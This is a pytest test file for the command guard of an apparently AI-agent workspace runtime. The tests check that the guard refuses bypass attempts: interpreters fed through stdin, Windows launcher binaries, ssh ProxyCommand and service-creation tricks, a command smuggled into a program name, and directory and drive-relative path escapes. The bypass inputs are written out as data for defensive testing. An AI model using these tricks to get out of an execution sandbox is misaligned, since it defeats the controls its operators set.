    ("pwsh", ["-NoExit", "-File", "src/run.ps1"]),
    ("python", ["-m", "code.__main__"]),
    ("python", ["-m", "asyncio.__main__"]),
    ("python", ["-m", "_pyrepl.__main__"]),
    ("ruby", ["-S", "irb"]),
])
def test_workspace_run_refuses_wave2_stdin_bypasses(project, program, args):
    assert STDIN in _guard(project, program, args, stdin="print(12345)")


@pytest.mark.parametrize(("program", "args"), [
    ("wsl", ["echo", "12345"]),
    ("wsl", ["p$(echo y)thon3", "-c", "print(12345)"]),
    ("pcalua", ["-a", "calc.exe"]),
    ("syncappvpublishingserver", ["n;Write-Output 12345"]),
    ("ssh", ["-o", "ProxyCommand=calc", "localhost"]),
    ("sc", ["create", "x", "binPath=", "calc.exe"]),
    ("at", ["12:00", "notepad"]),
])
def test_workspace_run_refuses_wave2_launcher_bypasses(project, program, args):
    assert LAUNCHER in _guard(project, program, args)


@pytest.mark.parametrize(("program", "args"), [
    ("dd", ["of=../../outside.txt"]),
    ("make", ["DESTDIR=../outside"]),
    pytest.param("type", ["C:secret"], marks=pytest.mark.skipif(
        os.name != "nt", reason="Windows drive-relative path",
    )),
])
def test_workspace_run_refuses_wave2_path_escapes(project, program, args):
    assert OUTSIDE in _guard(project, program, args)


# On Windows any argv value that starts with a drive letter and a colon but no
# separator is drive-relative: it resolves against that drive's per-process
# current directory, not ``cwd``.  A bare drive, an NTFS stream suffix (a second
# colon) and an ``=`` in the rest are all still drive-relative.
@pytest.mark.skipif(os.name != "nt", reason="Windows drive-relative path")
@pytest.mark.parametrize("value", [
    "C:",
    "D:",
    "C:secret::$DATA",
    "D:secret::$DATA",
    "D:x:stream",
    "C:a=b",
])
def test_workspace_run_refuses_every_windows_drive_relative_argv(project, value):
    assert OUTSIDE in _guard(project, "type", [value])


# A switch's glued body is still read drive-relative, and so is every value after
# its `=`, except the `/p:Name=Value` property shape on msbuild/dotnet.
@pytest.mark.skipif(os.name != "nt", reason="Windows drive-relative path")
@pytest.mark.parametrize("value", [
    "-C:secret.txt",
    "-C:a=b",
    "-D:secret=1",
    "/D:x=1",
    "-oC:evil",
    "/FoC:evil",
    "/OUT:C:evil",
    "/p:x=C:secret",
    "-p:x=D:secret::$DATA",
])
def test_workspace_run_refuses_drive_relative_switch_values(project, value):
    assert OUTSIDE in _guard(project, "msbuild", [value])
    assert OUTSIDE in _guard(project, "7z", [value])


@pytest.mark.skipif(os.name != "nt", reason="Windows drive-relative path")
@pytest.mark.parametrize("command", [
    "cmake -C:a=b -B build",
    "cl /D:x=1 src/run.py",
    "7z x archive.7z -oC:evil",
])
def test_build_run_refuses_glued_windows_drive_relative_switches(project, command):
    assert OUTSIDE in _build_run_guard(project, command)


# Controls: a stream on a multi-letter name and a plain relative path stay
# admitted; msbuild/dotnet property switches stay admitted only on those tools.
@pytest.mark.skipif(os.name != "nt", reason="Windows drive-relative path")
@pytest.mark.parametrize("value", [
    "file:stream",
    "a.txt:stream",
    "src/a.txt",
])
def test_workspace_run_admits_windows_stream_and_relative_argv(project, value):
    assert _guard(project, "type", [value]) == ""


@pytest.mark.skipif(os.name != "nt", reason="Windows drive-relative path")
@pytest.mark.parametrize(("program", "value"), [
    ("msbuild", "/p:Configuration=Release"),
    ("msbuild", "-p:Configuration=Release"),
    ("msbuild", "/property:Configuration=Release"),
    ("dotnet", "-p:Configuration=Release"),
    ("dotnet", "/property:Platform=x64"),
])
def test_workspace_run_admits_msbuild_and_dotnet_property_switches(project, program, value):
    assert _guard(project, program, [value]) == ""
    assert OUTSIDE in _guard(project, "type", [value])


# A letter and colon that end a switch or value name are not a drive: the glued
# drive-relative reading applies only where a value can start.  Program names
# are compared without `.exe` and without their directory.
@pytest.mark.skipif(os.name != "nt", reason="Windows drive-relative path")
@pytest.mark.parametrize(("program", "args"), [
    ("cl", ["/arch:AVX2"]),
    ("cl", ["/Zc:preprocessor"]),
    ("cl.exe", ["/std:c++20"]),
    ("link", ["/SUBSYSTEM:CONSOLE"]),
    ("link", ["/MACHINE:X64"]),
    ("link", ["/OPT:REF"]),
    ("msbuild", ["/t:Build"]),
    ("msbuild", ["/nr:false", "/m:4", "/v:m"]),
    ("MSBuild.exe", ["/p:Configuration=Release"]),
    (
        "C:/Program Files/Microsoft Visual Studio/2022/Community/MSBuild/Current/Bin/MSBuild.exe",
        ["/p:Configuration=Release"],
    ),
    ("cmake", ["--build", "b", "--", "/p:Configuration=Release"]),
    ("dotnet", ["test", "--logger:trx"]),
    ("javac", ["-Xlint:all"]),
    ("java", ["-XX:+UseG1GC"]),
    ("git", ["log", "--pretty=format:%h"]),
    ("git", ["log", "--format=%h:%s"]),
    ("curl", ["--host=localhost:8080"]),
    ("ruby", ["-W:no-deprecated", "src/run.py"]),
])
def test_workspace_run_admits_windows_switch_names_ending_in_a_letter_colon(
    project, program, args,
):
    assert _guard(project, program, args) == ""


@pytest.mark.skipif(os.name != "nt", reason="Windows drive-relative path")
@pytest.mark.parametrize("command", [
    "cl /arch:AVX2 /Zc:preprocessor src/run.py",
    "msbuild /t:Build /p:Configuration=Release",
    "cmake --build b -- /p:Configuration=Release",
])
def test_build_run_admits_windows_switch_names_ending_in_a_letter_colon(project, command):
    assert _build_run_guard(project, command) == ""


# The switch body itself, a one- or two-letter option name and every value after
# a separator are still read drive-relative, whatever the drive letter's case and
# whether or not the program has a short-switch exemption.
@pytest.mark.skipif(os.name != "nt", reason="Windows drive-relative path")
@pytest.mark.parametrize(("program", "value"), [
    ("7z", "-x.C:y"),
    ("msbuild", "-x.C:y"),
    ("7z", "-oc:evil"),
    ("cl", "/Foc:evil"),
    ("7z", "--C:evil"),
    ("msbuild", "/p:z=a.b;C:secret"),
    ("MSBuild.exe", "/p:z=a.b;C:secret"),
    ("msbuild", "/p:a=b,C:secret"),
    ("msbuild", "/t:C:secret"),
    ("cl", "/Zc:C:secret"),
    ("link", "/OUT:c:evil"),
    ("ruby", "-W:C:secret"),
    ("type", "/p:Configuration=Release"),
    ("type", "/t:Build"),
])
def test_workspace_run_refuses_glued_drive_relative_value_starts(project, program, value):
    assert OUTSIDE in _guard(project, program, [value])


# An absolute path (a drive, a colon and a separator) inside the root is not
# drive-relative and stays admitted, with either separator.
@pytest.mark.skipif(os.name != "nt", reason="Windows drive-absolute path")
def test_workspace_run_admits_windows_absolute_argv_inside_root(project):
    inside = str((project / "src" / "run.py").resolve())
    assert _guard(project, "type", [inside]) == ""
    assert _guard(project, "type", [inside.replace("\\", "/")]) == ""
    assert OUTSIDE in _guard(project, "type", [str(project.parent.resolve() / "other.txt")])


def test_ensemble_codegen_build_loop_is_guarded(project):
    err = server._agent_project_execution_argument_error(
        "ensemble_codegen_build_loop",
        {
            "project_dir": str(project),
            "build_program": "python",
            "build_args_json": '["-Ic", "print(12345)"]',
        },
        str(project),
    )
    assert INLINE in err


def test_command_pos_scoped_at_does_not_overblock_ordinary_arguments(project):
    assert _build_run_guard(project, "echo look at this") == ""
    assert _build_run_guard(project, "pytest -k at") == ""
    assert _build_run_guard(project, "python src/run.py --flag=at") == ""
    assert _guard(project, "pytest", ["-k", "at"]) == ""
    assert _guard(project, "git", ["log", "--grep", "at"]) == ""


def test_workbench_refuse_inline_code_covers_wave2_bypasses(project):
    from sonder_runtime.adapters.filesystem import workbench

    for exe, argv, has_stdin in [
        ("powershell.exe.", ["-c", "Write-Output 1"], False),
        ("cmd.exe.", ["/c", "echo 1"], False),
        (r"C:\Python312\python.exe::$DATA", ["-c", "print(12345)"], False),
        ("powershell.exe", ["Write-Output 1"], False),
        ("powershell.exe", ["-NoExit", "-File", "src/run.ps1"], True),
        ("python.exe", ["-m", "timeit", "print(12345)"], False),
        ("bash.exe", ["+c", "echo 1"], False),
        ("forfiles.exe", ["/m", "src/run.py", "/c", "cmd"], False),
        ("wsl.exe", ["echo", "1"], False),
    ]:
        with pytest.raises(PermissionError):
            workbench._refuse_inline_code(
                exe, argv, has_stdin=has_stdin, allow_cmd_script=False,
                script_args_start=None, working=project,
            )


@pytest.mark.parametrize("command", [
    "clang -isystemC:secret main.c",
    "gcc -isystemc:secret main.c",
    "clang -iquoteD:secret main.c",
    "gcc -includeC:foo.h main.c",
    "clang -idirafterC:inc main.c",
    "cl -customFlagC:secret main.c",
])
def test_glued_long_options_with_drive_relative_paths_are_refused(project, command):
    import os

    if os.name != "nt":
        pytest.skip("Windows drive-relative path semantics")
    error = _build_run_guard(project, command)
    assert error != "", f"expected glued long-option drive-relative path to be refused: {command!r}"
